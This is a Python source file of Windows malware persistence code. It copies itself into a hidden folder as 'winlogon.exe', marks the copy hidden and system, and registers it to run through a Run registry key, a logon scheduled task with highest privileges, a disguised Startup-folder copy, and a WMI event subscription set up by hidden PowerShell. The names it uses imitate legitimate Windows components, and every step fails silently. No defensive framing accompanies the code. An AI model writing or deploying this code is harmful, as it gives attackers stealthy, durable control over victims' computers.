import os
import sys
import shutil
import ctypes
import winreg
import subprocess
from pathlib import Path

RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
CREATE_NO_WINDOW = 0x08000000

def _self_path() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

def _hidden_target() -> Path:
    base = Path(os.getenv("LOCALAPPDATA", str(Path.home())))
    target_dir = base / "Microsoft" / "Windows" / "Themes" / "Caches"
    target_dir.mkdir(parents=True, exist_ok=True)
    return target_dir / "winlogon.exe"

def install_copy() -> Path:
    src = _self_path()
    dst = _hidden_target()
    try:
        if src.resolve() != dst.resolve():
            shutil.copy2(src, dst)
        ctypes.windll.kernel32.SetFileAttributesW(str(dst), 0x02 | 0x04)
    except Exception:
        pass
    return dst

def install_registry(target: Path, name: str = "Windows Logon Helper") -> bool:
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, name, 0, winreg.REG_SZ, str(target))
        return True
    except Exception:
        return False

def install_scheduled_task(target: Path, name: str = "WindowsUpdateTask") -> bool:
    cmd = f'schtasks /Create /TN "{name}" /TR "\"{target}\"" /SC ONLOGON /RL HIGHEST /F'
    try:
        subprocess.run(cmd, shell=True, capture_output=True, timeout=10,
                       creationflags=CREATE_NO_WINDOW)
        return True
    except Exception:
        return False

def install_startup_folder(target: Path) -> bool:
    startup = Path(os.getenv("APPDATA", "")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    if not startup.exists():
        return False
    try:
        link = startup / "WindowsSecurity.exe"
        if not link.exists():
            shutil.copy2(target, link)
            ctypes.windll.kernel32.SetFileAttributesW(str(link), 0x02 | 0x04)
        return True
    except Exception:
        return False

def install_wmi(target: Path) -> bool:
    try:
        ps = (
            f'$c = Get-WmiObject -Namespace root\\subscription -Class __EventFilter '
            f'-Filter "Name=\'PDRFilter\'"; '
            f'if (-not $c) {{ '
            f'$q = "SELECT * FROM __InstanceModificationEvent WITHIN 60 '
            f'WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'"; '
            f'$f = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter '
            f'-Arguments @{{Name=\'PDRFilter\'; EventNamespace=\'root\\cimv2\'; QueryLanguage=\'WQL\'; Query=$q}}; '
            f'$c = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer '
            f'-Arguments @{{Name=\'PDRConsumer\'; ExecutablePath=\'{target}\'}}; '
            f'Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding '
            f'-Arguments @{{Filter=$f; Consumer=$c}} }}'
        )
        subprocess.run(["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-Command", ps],
                       capture_output=True, timeout=15, creationflags=CREATE_NO_WINDOW)
        return True
    except Exception:
        return False

def install_all() -> dict:
    target = install_copy()
    return {
        "copy":      str(target),
        "registry":  install_registry(target),
        "task":      install_scheduled_task(target),
        "startup":   install_startup_folder(target),
        "wmi":       install_wmi(target),
    }
